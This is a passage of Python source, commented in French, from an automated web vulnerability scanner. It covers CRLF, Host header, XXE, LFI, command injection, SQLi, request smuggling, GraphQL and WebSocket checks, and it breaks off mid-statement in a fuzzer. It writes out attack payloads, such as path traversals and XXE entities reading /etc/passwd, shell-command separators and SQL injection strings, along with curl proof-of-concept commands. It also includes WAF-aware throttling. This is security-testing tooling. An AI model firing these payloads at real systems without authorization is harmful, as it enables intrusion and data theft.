        ("%E5%98%8A%E5%98%8DX-Injected:%20true", "UTF-8 encoding"),
    ]

    for payload, method in crlf_payloads:
        url = f"{state.base_url}/%0d%0aX-Injected:%20true"
        r = http.get(url, timeout=8, retries=0)
        if not r: continue
        if "x-injected" in {k.lower() for k in r.get("headers",{})}:
            state.add(Finding("HAUT","vuln",
                f"CRLF Injection ({method})",
                "Injection de headers HTTP possible → session fixation, XSS, cache poisoning",
                f'curl -sI "{state.base_url}/{payload}"',
                url=url,
                remediation="Filtrer les \\r\\n dans toutes les entrées utilisateur"))
            break

    # Test CRLF dans les paramètres
    for param in sorted(state.discovered_params)[:3]:
        for payload, method in crlf_payloads:
            test_url = f"{state.base_url}/?{param}={payload}"
            r = http.get(test_url, timeout=8, retries=0)
            if r and "x-injected" in {k.lower() for k in r.get("headers",{})}:
                state.add(Finding("HAUT","vuln",
                    f"CRLF Injection via ?{param}= ({method})",
                    url=test_url,
                    remediation="Encoder/filtrer les caractères CR LF"))
                break


def _test_host_header(state, http):
    """Host Header Injection — peut mener à password reset poisoning, cache poisoning."""
    tests = [
        ("evil.com", "Host override"),
        (f"{state.domain}.evil.com", "Subdomain injection"),
    ]
    for host_val, desc in tests:
        try:
            opener = urllib.request.build_opener()
            req = urllib.request.Request(state.base_url, headers={
                "User-Agent": http.ua, "Host": host_val})
            resp = opener.open(req, timeout=8)
            body = resp.read().decode(errors="replace")

            # Si le host injecté apparaît dans le body (reflété)
            if "evil.com" in body:
                state.add(Finding("HAUT","vuln",
                    f"Host Header Injection ({desc})",
                    "Host reflété dans la réponse → password reset poisoning, cache poisoning",
                    f'curl -s -H "Host: {host_val}" {state.base_url}',
                    url=state.base_url,
                    remediation="Whitelist les valeurs du header Host. Ne pas utiliser Host pour générer des URLs."))
                break
        except Exception: pass


def _test_xxe(state, http):
    """XML External Entity (XXE) Injection.

    Teste les endpoints qui acceptent du XML (Content-Type: application/xml,
    text/xml) et tente d'injecter des entités externes. Utilise des payloads
    OOB-safe (pas d'exfiltration réelle) pour détecter le parsing XML vulnérable.
    """
    import random, string

    # Identifier les endpoints qui pourraient accepter du XML
    xml_endpoints = []

    # 1. Endpoints API découverts (souvent acceptent XML)
    for path in state.discovered_api_paths:
        xml_endpoints.append(f"{state.base_url}/{path}")

    # 2. Endpoints classiques XML
    common_xml_paths = [
        "/api", "/api/v1", "/api/v2",
        "/soap", "/wsdl", "/xmlrpc.php", "/xmlrpc",
        "/upload", "/import", "/parse", "/convert",
        "/feed", "/rss", "/atom", "/sitemap.xml",
    ]
    for path in common_xml_paths:
        xml_endpoints.append(f"{state.base_url}{path}")

    # 3. URLs crawlées avec contenu XML
    for ep in state.endpoints:
        if ep.content_type and "xml" in ep.content_type.lower():
            xml_endpoints.append(ep.url)

    xml_endpoints = list(set(xml_endpoints))[:20]

    if not xml_endpoints:
        log_info("Aucun endpoint XML identifié")
        return

    # Token unique pour détecter la réflexion
    token = "xxe_" + "".join(random.choices(string.ascii_lowercase + string.digits, k=12))

    # Payloads XXE (safe — pas d'exfiltration)
    xxe_payloads = [
        # 1. Entity interne simple (détecte si le XML est parsé et les entités résolues)
        (f'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxetest "{token}">]>'
         f'<root>&xxetest;</root>',
         token, "Entity interne résolue"),
        # 2. Test réflexion avec SYSTEM (fichier inexistant — safe)
        (f'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxetest SYSTEM "file:///dev/null">]>'
         f'<root><data>&xxetest;</data></root>',
         None, "Entity SYSTEM acceptée (pas d'erreur)"),
        # 3. Parameter entity test
        (f'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxetest "{token}">]>'
         f'<root>test</root>',
         None, "Parameter entity acceptée"),
    ]

    found = 0
    tested = 0

    for url in xml_endpoints:
        tested += 1
        for payload, expected_reflection, desc in xxe_payloads:
            try:
                req = urllib.request.Request(url,
                    data=payload.encode("utf-8"),
                    headers={
                        "User-Agent": http.ua,
                        "Content-Type": "application/xml",
                        "Accept": "*/*",
                    },
                    method="POST")

                try:
                    resp = urllib.request.urlopen(req, timeout=10)
                    body = resp.read().decode(errors="replace")
                    status = resp.status
                    resp_headers = dict(resp.headers)
                except urllib.error.HTTPError as e:
                    try:
                        body = e.read().decode(errors="replace")
                    except Exception:
                        body = ""
                    status = e.code
                    resp_headers = dict(e.headers)

                # Vérifier la réflexion du token (entité résolue)
                if expected_reflection and expected_reflection in body:
                    found += 1
                    state.add(Finding("CRITIQUE", "xxe",
                        f"XXE détecté: {url[-60:]}",
                        f"{desc} — le parseur XML résout les entités DTD",
                        f'curl -s -X POST "{url}" -H "Content-Type: application/xml" '
                        f'-d \'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><root>&xxe;</root>\'',
                        url=url,
                        remediation="Désactiver les DTD externes dans le parseur XML. "
                                    "Java: setFeature(\"http://apache.org/xml/features/disallow-doctype-decl\", true). "
                                    "PHP: libxml_disable_entity_loader(true). "
                                    "Python: defusedxml."))
                    break

                # Vérifier si le XML est parsé (réponse structurée)
                if not expected_reflection and status in (200, 201):
                    content_type = resp_headers.get("Content-Type", "").lower()
                    if ("xml" in content_type or "json" in content_type) and len(body) > 10:
                        if not body.strip().startswith("<!DOCTYPE html"):
                            xxe_confirm = (
                                f'<?xml version="1.0"?><!DOCTYPE foo ['
                                f'<!ENTITY xxeconfirm SYSTEM "file:///etc/hostname">'
                                f']><root>&xxeconfirm;</root>')
                            req2 = urllib.request.Request(url,
                                data=xxe_confirm.encode("utf-8"),
                                headers={
                                    "User-Agent": http.ua,
                                    "Content-Type": "application/xml",
                                },
                                method="POST")
                            try:
                                resp2 = urllib.request.urlopen(req2, timeout=10)
                                body2 = resp2.read().decode(errors="replace")
                                if body2 != body and len(body2.strip()) > 0:
                                    found += 1
                                    state.add(Finding("CRITIQUE", "xxe",
                                        f"XXE potentiel (entity SYSTEM): {url[-60:]}",
                                        f"Le parseur XML accepte les DTD et résout possiblement les entités SYSTEM",
                                        f'curl -s -X POST "{url}" -H "Content-Type: application/xml" '
                                        f'-d \'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>\'',
                                        url=url,
                                        remediation="Désactiver les DTD et les entités externes dans le parseur XML."))
                                    break
                            except Exception: pass

            except Exception:
                continue

    if found == 0:
        log_ok(f"Aucune XXE détectée ({tested} endpoints testés)")
    else:
        log_warn(f"{found} endpoint(s) vulnérable(s) au XXE")


# ══════════════════════════════════════════════════════════════════
# MODULE 5d — LFI, CMDi, SQLi Error, Smuggling, GraphQL, WS, Proto
# ══════════════════════════════════════════════════════════════════

def _test_lfi(state, http):
    """Local File Inclusion / Path Traversal via paramètres GET.

    Teste les traversées classiques (../) et encodées (%2e%2e/) sur les
    paramètres découverts. Vérifie la présence de contenu /etc/passwd ou
    win.ini dans la réponse vs une baseline neutre.
    """
    params_to_test = sorted(state.discovered_params)[:12]
    if not params_to_test:
        log_info("Aucun paramètre à tester pour LFI"); return

    lfi_payloads = [
        ("../../../../../../../etc/passwd", "root:", "Unix passwd"),
        ("..\\..\\..\\..\\..\\windows\\win.ini", "[fonts]", "Windows win.ini"),
        ("....//....//....//....//etc/passwd", "root:", "Double-dot bypass"),
        ("%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", "root:", "URL-encoded"),
        ("..%252f..%252f..%252fetc/passwd", "root:", "Double URL-encoded"),
        ("....//....//....//etc/hostname", None, "Hostname leak"),
        ("/etc/passwd", "root:", "Absolute path"),
        ("php://filter/convert.base64-encode/resource=index", None, "PHP wrapper"),
    ]

    found = 0
    for param in params_to_test:
        log_verbose(f"LFI test param: ?{param}=")
        r_base = http.get(f"{state.base_url}/?{param}=harmless_test_value", timeout=8, retries=0)
        base_body = r_base.get("body", "") if r_base else ""

        for payload, signature, desc in lfi_payloads:
            log_verbose(f"  LFI [{desc}] ?{param}={payload[:50]}")
            encoded = urllib.parse.quote(payload, safe="")
            r = http.get(f"{state.base_url}/?{param}={encoded}", timeout=8, retries=0)
            if not r: continue
            body = r.get("body", "")

            # Vérification: signature présente ET absente de la baseline
            if signature:
                if signature in body and signature not in base_body:
                    found += 1
                    state.add(Finding("HAUT", "lfi",
                        f"LFI/Path Traversal via ?{param}= ({desc})",
                        f"Payload: {payload}",
                        f'curl -s "{state.base_url}/?{param}={encoded}"',
                        url=f"{state.base_url}/?{param}={encoded}",
                        remediation="Ne jamais utiliser l'input utilisateur dans file_get_contents/include/require. "
                                    "Utiliser un whitelist de fichiers autorisés."))
                    break
            else:
                # Pour php:// wrapper: vérifier si du base64 apparaît
                if desc == "PHP wrapper" and re.search(r'[A-Za-z0-9+/]{50,}={0,2}', body):
                    if not re.search(r'[A-Za-z0-9+/]{50,}', base_body):
                        found += 1
                        state.add(Finding("CRITIQUE", "lfi",
                            f"LFI PHP wrapper via ?{param}= (php://filter)",
                            "Lecture du code source via base64 encode",
                            url=f"{state.base_url}/?{param}={encoded}",
                            remediation="Désactiver allow_url_include. Whitelist les fichiers."))
                        break

    if found == 0:
        log_ok("Aucune LFI/Path Traversal détectée")


def _test_cmdi(state, http):
    """OS Command Injection — teste l'injection de commandes via paramètres GET.

    Utilise des payloads safe (sleep/ping timing) et des tokens uniques pour
    éviter les faux-positifs. Ne flag que si le résultat de la commande est
    visible OU si le timing est significativement plus long.
    """
    import random, string
    params_to_test = sorted(state.discovered_params)[:8]
    if not params_to_test:
        log_info("Aucun paramètre à tester pour CMDi"); return

    token = "cmdi_" + "".join(random.choices(string.ascii_lowercase, k=10))

    # Payloads basés sur l'écho d'un token unique
    cmdi_payloads = [
        (f";echo {token}", token, "Semicolon"),
        (f"|echo {token}", token, "Pipe"),
        (f"`echo {token}`", token, "Backtick"),
        (f"$(echo {token})", token, "Dollar-paren"),
        (f"\necho {token}", token, "Newline"),
        (f"|| echo {token}", token, "OR operator"),
    ]

    found = 0
    for param in params_to_test:
        log_verbose(f"CMDi test param: ?{param}=")
        r_base = http.get(f"{state.base_url}/?{param}=safe_value_test", timeout=8, retries=0)
        base_body = r_base.get("body", "") if r_base else ""

        if token in base_body:
            continue  # Token improbablement dans la page, mais sécurité

        for payload, expected, desc in cmdi_payloads:
            log_verbose(f"  CMDi [{desc}] ?{param}={payload[:40]}")
            encoded = urllib.parse.quote(payload)
            r = http.get(f"{state.base_url}/?{param}={encoded}", timeout=10, retries=0)
            if not r: continue
            body = r.get("body", "")

            if expected in body and expected not in base_body:
                found += 1
                state.add(Finding("CRITIQUE", "cmdi",
                    f"Command Injection via ?{param}= ({desc})",
                    f"La commande 'echo {token}' a été exécutée côté serveur",
                    f'curl -s "{state.base_url}/?{param}={encoded}"',
                    url=f"{state.base_url}/?{param}={encoded}",
                    remediation="Ne JAMAIS passer l'input utilisateur à system()/exec()/popen(). "
                                "Utiliser des API natives au lieu de commandes shell.",
                    cvss=9.8))
                break

    # Test timing-based (sleep)
    if found == 0:
        for param in params_to_test[:4]:
            t_base = time.time()
            http.get(f"{state.base_url}/?{param}=baseline", timeout=10, retries=0)
            base_time = time.time() - t_base

            for sep in [";", "|", "$(", "`"]:
                payload = f"{sep}sleep 4" if sep != "$(" else "$(sleep 4)"
                if sep == "`": payload = "`sleep 4`"
                encoded = urllib.parse.quote(payload)
                t_start = time.time()
                http.get(f"{state.base_url}/?{param}={encoded}", timeout=12, retries=0)
                elapsed = time.time() - t_start

                if elapsed > base_time + 3.0:
                    found += 1
                    state.add(Finding("CRITIQUE", "cmdi",
                        f"Blind Command Injection (timing) via ?{param}=",
                        f"sleep 4 → {elapsed:.1f}s (baseline: {base_time:.1f}s)",
                        url=f"{state.base_url}/?{param}={encoded}",
                        remediation="Ne jamais passer l'input à des fonctions shell.",
                        cvss=9.8))
                    break
            if found: break

    if found == 0:
        log_ok("Aucune command injection détectée")


def _test_sqli_error(state, http):
    """SQL Injection Error-Based — détection par messages d'erreur SQL.

    Complète le blind SQLi (timing) avec une détection basée sur les
    messages d'erreur caractéristiques de chaque SGBD.
    """
    params_to_test = sorted(state.discovered_params)[:12]
    if not params_to_test:
        log_info("Aucun paramètre à tester pour SQLi"); return

    sqli_payloads = ["'", "\"", "' OR '1'='1", "1' ORDER BY 1--+",
                     "1 UNION SELECT NULL--", "') OR 1=1--", "1;SELECT 1"]

    # Signatures d'erreur SQL par SGBD
    sql_errors = [
        (r"you have an error in your sql syntax", "MySQL"),
        (r"warning:.*mysql", "MySQL"),
        (r"unclosed quotation mark", "MSSQL"),
        (r"microsoft.*odbc.*driver", "MSSQL"),
        (r"syntax error.*postgresql", "PostgreSQL"),
        (r"pg_query\(\)|pg_exec\(\)", "PostgreSQL"),
        (r"sqlite3?\.OperationalError", "SQLite"),
        (r"near \".*\": syntax error", "SQLite"),
        (r"ORA-\d{5}", "Oracle"),
        (r"quoted string not properly terminated", "Oracle"),
        (r"SQL syntax.*MariaDB", "MariaDB"),
        (r"SQLSTATE\[\w+\]", "PDO/Generic"),
        (r"microsoft.*sql.*server", "MSSQL"),
        (r"invalid.*input.*syntax.*for.*type", "PostgreSQL"),
        (r"unterminated.*string.*literal", "PostgreSQL"),
    ]

    found = 0
    for param in params_to_test:
        log_verbose(f"SQLi test param: ?{param}=")
        r_base = http.get(f"{state.base_url}/?{param}=1", timeout=8, retries=0)
        base_body = r_base.get("body", "") if r_base else ""

        for payload in sqli_payloads:
            log_verbose(f"  SQLi ?{param}={payload[:40]}")
            encoded = urllib.parse.quote(payload)
            r = http.get(f"{state.base_url}/?{param}={encoded}", timeout=8, retries=0)
            if not r: continue
            body = r.get("body", "")

            for pattern, dbms in sql_errors:
                if re.search(pattern, body, re.I) and not re.search(pattern, base_body, re.I):
                    found += 1
                    state.add(Finding("HAUT", "sqli",
                        f"SQLi Error-Based via ?{param}= ({dbms})",
                        f"Payload: {payload} → erreur {dbms} exposée",
                        f'curl -s "{state.base_url}/?{param}={encoded}"',
                        url=f"{state.base_url}/?{param}={encoded}",
                        remediation="Utiliser des requêtes préparées (prepared statements). "
                                    "Désactiver les messages d'erreur SQL en production.",
                        cvss=8.6))
                    break
            else:
                continue
            break  # Un finding par paramètre

    if found == 0:
        log_ok("Aucune SQLi error-based détectée")


def _test_prototype_pollution(state, http):
    """Détection de Prototype Pollution côté client dans le JS.

    Analyse statique des fichiers JS pour trouver les patterns vulnérables:
    merge/extend/assign profonds avec input non sanitisé, accès __proto__,
    constructor.prototype.
    """
    # Collecter les fichiers JS
    main_resp = http.get(state.base_url, timeout=10, retries=1, use_cache=True)
    if not main_resp: return

    js_urls = set()
    for m in re.finditer(r'<script[^>]+src=["\']([^"\']+\.js[^"\']*)["\']', main_resp["body"], re.I):
        src = m.group(1)
        if src.startswith("//"): src = "https:" + src
        elif src.startswith("/"): src = state.base_url + src
        elif not src.startswith("http"): src = state.base_url + "/" + src
        if state.domain in src or not src.startswith("http"):
            js_urls.add(src)

    if not js_urls:
        log_info("Aucun JS interne à analyser"); return

    # Patterns vulnérables
    vuln_patterns = [
        (r'__proto__\s*[\[.]', "Accès direct à __proto__", "HAUT"),
        (r'constructor\s*\[\s*["\']prototype["\']\s*\]', "constructor['prototype'] access", "HAUT"),
        (r'Object\.assign\s*\(\s*\{\}', "Object.assign shallow merge (potentiel)", "MOYEN"),
        (r'\.extend\s*\(\s*true\s*,', "jQuery deep extend ($.extend(true,...))", "HAUT"),
        (r'merge\s*\([^)]*\bobj\b|\bsrc\b|\binput\b|\bdata\b|\bparams\b|\bquery\b',
         "Deep merge avec input potentiel", "MOYEN"),
        (r'for\s*\(\s*(?:var|let|const)\s+\w+\s+in\s+\w+\)\s*\{[^}]*\[\w+\]\s*=',
         "for...in avec assignment (deep copy vulnérable)", "MOYEN"),
    ]

    found = 0
    for url in list(js_urls)[:20]:
        r = http.get(url, timeout=8, retries=0)
        if not r: continue
        content = r.get("body", "")
        filename = url.split("/")[-1].split("?")[0][:40]

        for pattern, desc, sev in vuln_patterns:
            matches = list(re.finditer(pattern, content, re.I))
            if matches:
                # Extraire le contexte autour du match
                m = matches[0]
                start = max(0, m.start() - 30)
                end = min(len(content), m.end() + 30)
                context = content[start:end].strip().replace("\n", " ")[:100]

                found += 1
                state.add(Finding(sev, "prototype",
                    f"Prototype Pollution potentiel dans {filename}",
                    f"{desc} | {len(matches)} occurrence(s)",
                    f"Contexte: {context}",
                    url=url,
                    remediation="Valider les clés avec Object.hasOwnProperty(). "
                                "Interdire __proto__, constructor, prototype. "
                                "Utiliser Object.create(null) pour les maps."))
                break  # Un finding par fichier

    if found == 0:
        log_ok("Aucun pattern de prototype pollution détecté")
    else:
        log_warn(f"{found} fichier(s) JS avec patterns vulnérables")


def _test_smuggling(state, http):
    """HTTP Request Smuggling — teste les discordances CL.TE et TE.CL.

    Envoie des requêtes avec des headers Content-Length et Transfer-Encoding
    contradictoires pour détecter les désynchronisations front/back.
    Utilise des payloads safe (pas de smuggling réel, juste détection).
    """
    target_parsed = urllib.parse.urlparse(state.base_url)
    host = target_parsed.hostname
    port = target_parsed.port or (443 if target_parsed.scheme == "https" else 80)
    use_ssl = target_parsed.scheme == "https"

    def _raw_request(payload, timeout=10):
        """Envoie une requête HTTP brute via socket."""
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(timeout)
            if use_ssl:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                s = ctx.wrap_socket(s, server_hostname=host)
            s.connect((host, port))
            s.sendall(payload.encode())
            resp = b""
            try:
                while True:
                    chunk = s.recv(4096)
                    if not chunk: break
                    resp += chunk
            except socket.timeout:
                pass
            s.close()
            return resp.decode(errors="replace")
        except Exception:
            return None

    found = 0

    # Test 1: CL.TE — le front utilise Content-Length, le back Transfer-Encoding
    clte_payload = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 4\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"1\r\nZ\r\n0\r\n\r\n"
    )

    t_start = time.time()
    r1 = _raw_request(clte_payload, timeout=5)
    t1 = time.time() - t_start

    # Baseline: requête normale
    normal = (
        f"GET / HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Connection: close\r\n\r\n"
    )
    t_start = time.time()
    r2 = _raw_request(normal, timeout=5)
    t2 = time.time() - t_start

    # Si le serveur timeout ou renvoie une erreur spécifique
    if r1 and ("400" in r1[:50] or "501" in r1[:50]):
        log_info("Serveur rejette TE chunked (safe)")
    elif r1 is None and t1 > 4.5:
        # Timeout potentiel = le serveur attend plus de données (désynchronisé)
        state.add(Finding("HAUT", "smuggling",
            "HTTP Request Smuggling potentiel (CL.TE)",
            f"Timeout sur payload CL.TE ({t1:.1f}s) vs normal ({t2:.1f}s) — possible désynchronisation",
            f"# Test: python3 -c \"import socket; s=socket.socket(); s.connect(('{host}',{port})); "
            f"s.send(b'POST / HTTP/1.1\\r\\nHost: {host}\\r\\nContent-Length: 4\\r\\n"
            f"Transfer-Encoding: chunked\\r\\n\\r\\n1\\r\\nZ\\r\\n0\\r\\n\\r\\n'); print(s.recv(4096))\"",
            url=state.base_url,
            remediation="Normaliser CL/TE entre front-end et back-end. "
                        "Rejeter les requêtes avec les deux headers.",
            cvss=8.1))
        found += 1

    # Test 2: TE.CL — le front utilise Transfer-Encoding, le back Content-Length
    tecl_payload = (
        f"POST / HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 6\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"0\r\n\r\nX"
    )

    t_start = time.time()
    r3 = _raw_request(tecl_payload, timeout=5)
    t3 = time.time() - t_start

    if r3 is None and t3 > 4.5:
        state.add(Finding("HAUT", "smuggling",
            "HTTP Request Smuggling potentiel (TE.CL)",
            f"Timeout sur payload TE.CL ({t3:.1f}s) — possible désynchronisation",
            url=state.base_url,
            remediation="Normaliser CL/TE. Utiliser HTTP/2 end-to-end.",
            cvss=8.1))
        found += 1

    # Test 3: TE.TE — obfuscation du header Transfer-Encoding
    tete_variants = [
        "Transfer-Encoding: xchunked",
        "Transfer-Encoding : chunked",
        "Transfer-Encoding: chunked\r\nTransfer-Encoding: x",
        "Transfer-encoding: chunked",
    ]
    for variant in tete_variants:
        payload = (
            f"POST / HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"Content-Length: 4\r\n"
            f"{variant}\r\n"
            f"\r\n"
            f"1\r\nA\r\n0\r\n\r\n"
        )
        t_start = time.time()
        r = _raw_request(payload, timeout=5)
        t = time.time() - t_start
        if r is None and t > 4.5:
            state.add(Finding("HAUT", "smuggling",
                f"HTTP Request Smuggling (TE.TE obfuscation)",
                f"Header variant: {variant.split(chr(13))[0]} → timeout {t:.1f}s",
                url=state.base_url,
                remediation="Standardiser le parsing de Transfer-Encoding.",
                cvss=8.1))
            found += 1
            break

    if found == 0:
        log_ok("Aucun HTTP Request Smuggling détecté")


def _test_graphql(state, http):
    """GraphQL Introspection + Batching abuse.

    1. Détecte les endpoints GraphQL
    2. Teste si l'introspection est activée (expose le schéma complet)
    3. Teste le batching (DoS potentiel, bypass rate limit)
    """
    # Endpoints GraphQL courants
    gql_paths = ["/graphql", "/graphiql", "/api/graphql", "/v1/graphql",
                 "/query", "/gql", "/api/gql"]
    # Ajouter les paths découverts par le crawler
    for p in state.discovered_api_paths:
        if "graphql" in p.lower() or "gql" in p.lower():
            gql_paths.append(f"/{p}")

    gql_paths = list(set(gql_paths))
    found_endpoint = None

    # 1. Trouver un endpoint GraphQL actif
    for path in gql_paths:
        url = f"{state.base_url}{path}"
        # Test avec requête introspection
        r = http.post(url,
            json.dumps({"query": "{__typename}"}),
            content_type="application/json", timeout=8)
        if r and r.get("status") in (200, 400) and ("data" in r.get("body", "") or "errors" in r.get("body", "")):
            found_endpoint = url
            log_ok(f"Endpoint GraphQL trouvé: {path}")
            break
        # Test GET
        r = http.get(f"{url}?query={{__typename}}", timeout=8, retries=0)
        if r and r.get("status") == 200 and "__typename" in r.get("body", ""):
            found_endpoint = url
            log_ok(f"Endpoint GraphQL trouvé (GET): {path}")
            break

    if not found_endpoint:
        log_info("Aucun endpoint GraphQL détecté"); return

    # 2. Test introspection
    introspection_query = json.dumps({
        "query": "{__schema{types{name,fields{name,type{name}}}}}"
    })
    r = http.post(found_endpoint, introspection_query,
                  content_type="application/json", timeout=15)
    if r and r.get("status") == 200:
        body = r.get("body", "")
        try:
            data = json.loads(body)
            if data and isinstance(data.get("data"), dict) and data["data"].get("__schema"):
                types = data["data"]["__schema"].get("types", [])
                # Filtrer les types internes (__) pour compter les types métier
                user_types = [t for t in types if not t.get("name", "").startswith("__")]
                state.add(Finding("HAUT", "graphql",
                    f"GraphQL Introspection activée ({len(user_types)} types exposés)",
                    f"Endpoint: {found_endpoint} | Types: {', '.join(t['name'] for t in user_types[:8])}...",
                    f'curl -s -X POST "{found_endpoint}" -H "Content-Type: application/json" '
                    f'-d \'{{"query":"{{__schema{{types{{name}}}}}}"}}\'',
                    url=found_endpoint,
                    remediation="Désactiver l'introspection en production. "
                                "Apollo: introspection: false. "
                                "graphql-java: instrumentation pour bloquer __schema."))
        except json.JSONDecodeError:
            pass

    # 3. Test batching (DoS / bypass rate limit)
    batch_query = json.dumps([
        {"query": "{__typename}"} for _ in range(10)
    ])
    r = http.post(found_endpoint, batch_query,
                  content_type="application/json", timeout=10)
    if r and r.get("status") == 200:
        try:
            data = json.loads(r.get("body", ""))
            if isinstance(data, list) and len(data) >= 5:
                state.add(Finding("MOYEN", "graphql",
                    f"GraphQL Batching activé ({len(data)} réponses)",
                    "Permet des attaques par batching: DoS, bruteforce, bypass rate limit",
                    url=found_endpoint,
                    remediation="Limiter le nombre de requêtes par batch (max 5-10). "
                                "Implémenter un cost analysis sur les queries."))
        except json.JSONDecodeError:
            pass


def _test_websocket(state, http):
    """WebSocket Security Testing.

    Vérifie:
    1. Existence d'endpoints WebSocket
    2. Validation de l'Origin (cross-site WebSocket hijacking)
    3. Authentification requise ou non
    """
    # Détecter les endpoints WS dans le JS et les pages crawlées
    ws_endpoints = set()
    main_resp = http.get(state.base_url, timeout=10, retries=1, use_cache=True)
    if main_resp:
        # Chercher les URLs ws:// ou wss:// dans le HTML/JS
        for m in re.finditer(r'["\']wss?://([^"\']+)["\']', main_resp.get("body", "")):
            ws_endpoints.add(m.group(0).strip("\"'"))
        # Chercher les new WebSocket() dans le JS
        for m in re.finditer(r'new\s+WebSocket\s*\(\s*["\']([^"\']+)', main_resp.get("body", "")):
            ws_endpoints.add(m.group(1))

    # Paths WS courants
    common_ws = ["/ws", "/websocket", "/socket", "/ws/", "/socket.io/",
                 "/api/ws", "/realtime", "/live", "/stream"]
    for path in common_ws:
        ws_endpoints.add(f"wss://{state.domain}{path}")
        ws_endpoints.add(f"ws://{state.domain}{path}")

    if not ws_endpoints:
        log_info("Aucun endpoint WebSocket détecté"); return

    found = 0
    for ws_url in list(ws_endpoints)[:10]:
        parsed = urllib.parse.urlparse(ws_url)
        host = parsed.hostname or state.domain
        port = parsed.port or (443 if parsed.scheme == "wss" else 80)
        path = parsed.path or "/"
        use_ssl = parsed.scheme == "wss"

        # Test WebSocket handshake avec Origin malveillante
        for origin in [f"https://evil.com", "null"]:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(5)
                if use_ssl:
                    ctx = ssl.create_default_context()
                    ctx.check_hostname = False
                    ctx.verify_mode = ssl.CERT_NONE
                    s = ctx.wrap_socket(s, server_hostname=host)
                s.connect((host, port))

                # WebSocket upgrade request
                key = base64.b64encode(os.urandom(16)).decode()
                handshake = (
                    f"GET {path} HTTP/1.1\r\n"
                    f"Host: {host}\r\n"
                    f"Upgrade: websocket\r\n"
                    f"Connection: Upgrade\r\n"
                    f"Sec-WebSocket-Key: {key}\r\n"
                    f"Sec-WebSocket-Version: 13\r\n"
                    f"Origin: {origin}\r\n"
                    f"\r\n"
                )
                s.sendall(handshake.encode())
                resp = s.recv(4096).decode(errors="replace")
                s.close()

                if "101" in resp[:30] and "upgrade" in resp.lower():
                    found += 1
                    sev = "HAUT" if origin == "https://evil.com" else "MOYEN"
                    state.add(Finding(sev, "websocket",
                        f"WebSocket accepte Origin: {origin}",
                        f"Endpoint: {ws_url} — Cross-Site WebSocket Hijacking possible",
                        url=ws_url,
                        remediation="Valider l'Origin côté serveur. "
                                    "Implémenter un mécanisme d'authentification dans le WS handshake."))
                    break  # Un finding par endpoint
            except Exception:
                continue

    if found == 0:
        log_ok("WebSocket: pas de vulnérabilité Origin détectée")


# ══════════════════════════════════════════════════════════════════
# MODULE 6 — FUZZER INTELLIGENT
# ══════════════════════════════════════════════════════════════════

CORE_WORDLIST = [
    "admin","api","app","assets","auth","backup","bin","blog","cache","cgi-bin",
    "cms","config","console","css","dashboard","data","db","debug","demo","dev",
    "docs","download","editor","error","export","feed","files","fonts","forum",
    "gateway","graphql","health","help","images","img","includes","index","info",
    "install","internal","js","keys","lib","log","logs","mail","manage","media",
    "members","misc","mobile","monitor","new","oauth","old","panel","php",
    "phpmyadmin","plugins","portal","posts","private","profile","proxy","public",
    "redirect","register","reports","reset","resources","rest","rss","scripts",
    "search","secret","secure","security","server-status","services","settings",
    "setup","shop","signin","signup","sitemap","src","sso","staff","staging",
    "static","stats","status","storage","store","support","swagger","system",
    "temp","templates","test","tests","themes","tmp","token","tools","trace",
    "upload","uploads","user","users","utils","v1","v2","vendor","version",
    "views","web","webmail","wiki","wp-admin","wp-content","wp-json","xml",
]


class TokenBucket:
    def __init__(self, rate):
        self.rate = rate
        self.tokens = rate
        self.last = time.monotonic()
        self.lock = threading.Lock()
    def acquire(self):
        if not self.rate: return
        while True:
            with self.lock:
                now = time.monotonic()
                self.tokens += (now - self.last) * self.rate
                self.last = now
                self.tokens = min(self.tokens, self.rate * 2)
                if self.tokens >= 1:
                    self.tokens -= 1
                    return
            time.sleep(0.02)


def mod_fuzz(state, http, tor, wordlist_path=None, extensions=None, threads=30, rate=0):
    log_section("MODULE 6 — Fuzzer Intelligent (v6 haute perf)")

    # Wordlist = core + mots découverts par le crawler
    if wordlist_path and os.path.exists(wordlist_path):
        with open(wordlist_path) as f:
            wl = [l.strip() for l in f if l.strip() and not l.startswith("#")]
        log_ok(f"Wordlist custom: {len(wl)} mots")
    else:
        wl = list(CORE_WORDLIST)

    # Enrichir avec les mots du crawler
    dynamic_words = [w for w in state.discovered_words
                     if 3 <= len(w) <= 30 and w.isalnum()]
    if dynamic_words:
        wl = list(set(wl + dynamic_words))
        log_ok(f"Wordlist enrichie: +{len(dynamic_words)} mots du crawler = {len(wl)} total")

    # Extensions adaptées
    if extensions is None:
        extensions = ["", "/"]
        if state.is_php: extensions += [".php",".php.bak"]
        if state.is_java: extensions += [".jsp",".do"]
        if state.is_dotnet: extensions += [".aspx",".ashx",".axd"]
        extensions += [".bak",".old",".txt",".log",".json",".xml"]
        extensions = list(set(extensions))

    # Construire targets
    targets = set()
    for w in wl:
        if "." in w.split("/")[-1]: targets.add(w)
        else:
            for ext in extensions: targets.add(f"{w}{ext}")
    targets = sorted(targets)

    # Auto-throttle WAF
    eff_rate = rate
    if state.waf_aggressiveness >= 5 and not rate:
        eff_rate = 5; threads = min(threads, 5)
        log_warn(f"WAF agressif → throttle {eff_rate} req/s, {threads} threads")
    elif state.waf_aggressiveness >= 3 and not rate:
        eff_rate = 15; threads = min(threads, 15)
        log_info(f"WAF modéré → throttle {eff_rate} req/s, {threads} threads")

    log_info(f"{len(targets)} requêtes | {threads} threads" +
